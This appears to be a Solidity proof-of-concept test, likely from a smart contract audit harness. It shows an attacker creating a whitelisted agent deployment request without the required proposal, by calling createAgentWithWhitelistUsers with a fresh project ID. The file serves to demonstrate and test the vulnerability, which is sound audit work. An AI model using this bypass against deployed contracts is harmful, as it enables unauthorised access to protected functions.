// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_128_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 4242;

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);
        blueprint.addWhitelistAddress(attacker);

        bytes32 freshProjectId = keccak256("project-without-proposal");
        address privateWorker = address(0xBEEF);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            freshProjectId,
            "dummy-base64-proposal",
            privateWorker,
            "https://server.example",
            tokenId
        );

        bool ok = _bypass("whitelistAgentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "whitelist agent creation without proposal should succeed on vulnerable code");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "deployment request was not created without a proposal"
        );
        assertTrue(blueprint.isWhitelistUser(attacker), "attacker should remain whitelisted");
    }
}
